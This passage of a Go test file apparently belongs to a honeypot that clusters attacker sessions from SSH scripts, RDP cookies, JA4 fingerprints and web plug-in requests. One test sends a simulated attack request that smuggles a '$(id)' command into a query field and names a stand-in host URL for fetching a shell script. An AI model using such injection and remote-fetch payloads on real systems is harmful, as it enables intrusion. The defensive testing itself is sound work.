	if viewOf(t, tr, d).ClusterID == c || viewOf(t, tr, e).ClusterID != c {
		t.Fatal("a one-liner must link within its /16 only")
	}
	if viewOf(t, tr, f).ClusterID == a {
		t.Fatal("an internal address linked")
	}
	if l := buf.events("cluster_link"); len(l) != 2 {
		t.Fatalf("links %v", l)
	}
}

// TestClusterExecFromSSH: an ssh exec of a script records its template: a later client in another
// network that runs the same script joins the session's cluster.
func TestClusterExecFromSSH(t *testing.T) {
	s, _ := trackServer(t)
	ln := netListen(t)
	go s.ServeSSH(ln, "bwp-db01")
	web, _ := s.T.Resolve(nil, "fp|192.0.2.95")
	cl, err := ssh.Dial("tcp", ln.Addr().String(), &ssh.ClientConfig{User: "bwpadmin", Auth: []ssh.AuthMethod{ssh.Password(s.T.Issue(web, "ssh", "bwpadmin@bwp-db01"))},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 5 * time.Second})
	if err != nil {
		t.Fatal(err)
	}
	defer cl.Close()
	se, err := cl.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	se.Run(trackScript) // its exit status does not matter
	b, _ := s.T.Resolve(nil, "ssh|203.0.113.9")
	s.execSignal(b, "203.0.113.9:40000", trackScript)
	if v := viewOf(t, s.T, b.ID); v.ClusterID != s.T.Root(web).ID || !slices.Contains(v.ClusterRules, "tpl") {
		t.Fatalf("the same script elsewhere: %+v", v)
	}
}

// TestClusterRDPRule: an RDP client (cookie, requested protocols, JA4) links within its /32 here (no
// AS table; IPv6 /48 networks of one /32) when its cookie is rare, only within its /48 when the
// cookie is a common account name, and within one AS when the feed has an AS table. A rare cookie
// and its client's JA4 are observables; a common cookie's are not.
func TestClusterRDPRule(t *testing.T) {
	const j1, j2, j3 = "t10i410400_0a1b2c3d4e5f_6a7b8c9d0e1f", "t13i100800_1b2c3d4e5f6a_7b8c9d0e1f2a", "t12i200700_2c3d4e5f6a7b_8c9d0e1f2a3b"
	tr, buf, clk := trackTracker(t)
	tr.IOC, _ = LoadIOCs("", nil)
	try := func(tr *Tracker, ip, cookie string, protocols uint32, ja4 string) string {
		clk.add(time.Second)
		a, _ := tr.Resolve(nil, "rdp|"+ip)
		(&Server{T: tr}).rdpSignal(a, ip, cookie, protocols, ja4)
		return a.ID
	}
	a := try(tr, "2001:db8:1::7", "scanbot", 3, j1)
	b := try(tr, "2001:db8:2::7", "scanbot", 3, j1)   // another /48 of the /32: a rare cookie joins
	c := try(tr, "2001:db8:3::7", "scanbot", 3, j2)   // another JA4
	d := try(tr, "2001:db8:4::7", "scanbot", 1, j1)   // other protocols
	h := try(tr, "2001:db8:7::7", "scanbot", 3, "")   // no client hello
	e := try(tr, "2001:db8:5::7", "Administr", 3, j3) // a common cookie
	f := try(tr, "2001:db8:6::7", "Administr", 3, j3) // another /48: does not join
	g := try(tr, "2001:db8:5::8", "Administr", 3, j3) // the same /48: joins
	p := try(tr, "198.51.100.7", "scanbot", 3, j1)
	q := try(tr, "203.0.113.9", "scanbot", 3, j1) // another /16 and no AS table: does not join
	if v := viewOf(t, tr, b); v.ClusterID != a || fmt.Sprint(v.ClusterRules) != "[rdp]" {
		t.Fatalf("a rare cookie from one /32: %+v", v)
	}
	for _, x := range []string{c, d, h} {
		if viewOf(t, tr, x).ClusterID == a {
			t.Fatalf("%s joined", x)
		}
	}
	if viewOf(t, tr, f).ClusterID == e || viewOf(t, tr, g).ClusterID != e {
		t.Fatal("a common cookie must join within its /48 only")
	}
	if viewOf(t, tr, q).ClusterID == p {
		t.Fatal("joined across /16s with no AS table")
	}
	if l := buf.events("cluster_link"); len(l) != 2 {
		t.Fatalf("links %v", l)
	}
	tr.IOC.mu.Lock()
	ck, k1, k2, k3, common := tr.IOC.obs["rdp_cookie\x00scanbot"], tr.IOC.obs["ja4\x00"+j1], tr.IOC.obs["ja4\x00"+j2], tr.IOC.obs["ja4\x00"+j3], tr.IOC.obs["rdp_cookie\x00Administr"]
	tr.IOC.mu.Unlock()
	if ck == nil || len(ck.Advs) != 6 || slices.Contains(ck.Advs, h) || k1 == nil || k2 == nil || k3 != nil || common != nil {
		t.Fatalf("observables: cookie %+v, ja4 %v %v %v, common %v", ck, k1 != nil, k2 != nil, k3 != nil, common != nil)
	}

	tr2, _, _ := trackTracker(t)
	tr2.IOC, _ = LoadIOCs("", nil)
	asn, err := parseASN(strings.NewReader("198.51.100.0\t198.51.100.255\t64500\tZZ\tEXAMPLE-NET\n203.0.113.0\t203.0.113.255\t64500\tZZ\tEXAMPLE-NET\n"))
	if err != nil {
		t.Fatal(err)
	}
	tr2.IOC.ASN = asn
	p2, q2 := try(tr2, "198.51.100.7", "scanbot", 3, j1), try(tr2, "203.0.113.9", "scanbot", 3, j1)
	if viewOf(t, tr2, q2).ClusterID != viewOf(t, tr2, p2).ClusterID {
		t.Fatal("a rare cookie did not join within one AS")
	}
}

// trackRDP dials an RDP listener of s, sends the X.224 request with cookie and protocols, reads
// the Connection Confirm and gives the connection to step.
func trackRDP(t *testing.T, s *Server, cookie string, protocols uint32, step func(c net.Conn)) {
	t.Helper()
	ln := netListen(t)
	go s.ServeRDP(ln, s.P.RDPTLS)
	c, err := net.Dial("tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(10 * time.Second))
	c.Write(proto.X224Request(cookie, protocols))
	if _, err := readTPKT(c); err != nil {
		t.Fatal(err)
	}
	step(c)
}

// TestClusterRDPFromListener: the RDP listener records the rdp signal and the rare cookie's
// observables at its TLS step, both when the handshake works and when it fails after the hello.
// The cookie is no world account: one (k.haddad) counts as common.
func TestClusterRDPFromListener(t *testing.T) {
	for _, fail := range []bool{false, true} {
		s, buf := trackServer(t)
		s.T.IOC, _ = LoadIOCs("", s.P)
		trackRDP(t, s, "scanbot7", 3, func(c net.Conn) {
			cfg := &tls.Config{InsecureSkipVerify: true}
			if fail { // the client refuses the certificate after its hello: tls_failed
				cfg.VerifyPeerCertificate = func([][]byte, [][]*x509.Certificate) error { return errors.New("refused") }
			}
			tls.Client(c, cfg).Handshake()
		})
		var ja4 string
		for end := time.Now().Add(5 * time.Second); ja4 == ""; time.Sleep(10 * time.Millisecond) {
			if time.Now().After(end) {
				t.Fatalf("fail %v: no rdp TLS event", fail)
			}
			for _, e := range buf.events("listener") {
				if e["service"] == "rdp" && (!fail && e["phase"] == "tls" || fail && e["result"] == "tls_failed") {
					ja4, _ = e["ja4"].(string)
				}
			}
		}
		client := "scanbot7\x003\x00" + ja4
		key := "rdp\x00" + Hash(client)[:32] + "|" + s.T.scope("127.0.0.1")
		s.T.mu.Lock()
		_, sig := s.T.sigs[key]
		s.T.mu.Unlock()
		s.T.IOC.mu.Lock()
		ck, j := s.T.IOC.obs["rdp_cookie\x00scanbot7"], s.T.IOC.obs["ja4\x00"+ja4]
		s.T.IOC.mu.Unlock()
		if !sig || ck == nil || j == nil {
			t.Fatalf("fail %v: signal %v, cookie %v, ja4 %v", fail, sig, ck != nil, j != nil)
		}
	}
}

// TestClusterTemplateFromPlugins: the Vite and Node plug-ins' request events carry the template too.
func TestClusterTemplateFromPlugins(t *testing.T) {
	s, buf := trackServer(t)
	for _, x := range []struct{ svc, ev, target string }{
		{"vite", "vite", "/__track/run?form=country&operation=write&country=$(id)&cb=http://192.0.2.1:8080/x.sh"},
		{"rules", "node", "/__track/run?form=country&operation=write&country=$(id)&cb=http://192.0.2.1:8080/x.sh"},
	} {
		if s.service(x.svc) == nil {
			t.Fatalf("no %s service", x.svc)
		}
		req, _ := http.NewRequest("POST", x.target, strings.NewReader("token=AbC123dEf456gHi789jKl012mNo345pQ&cmd=id"))
		req.RemoteAddr = "198.51.100.7:40000"
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		if _, _, err := s.serviceStep(s.service(x.svc), req); err != nil {
			t.Fatal(err)
		}
		ev := buf.events(x.ev)
		if len(ev) == 0 {
			t.Fatalf("no %s event", x.ev)
		}
		if tpl, _ := ev[len(ev)-1]["tpl"].(string); len(tpl) != 32 {
			t.Fatalf("%s event %v", x.ev, ev[len(ev)-1])
		}
	}
}
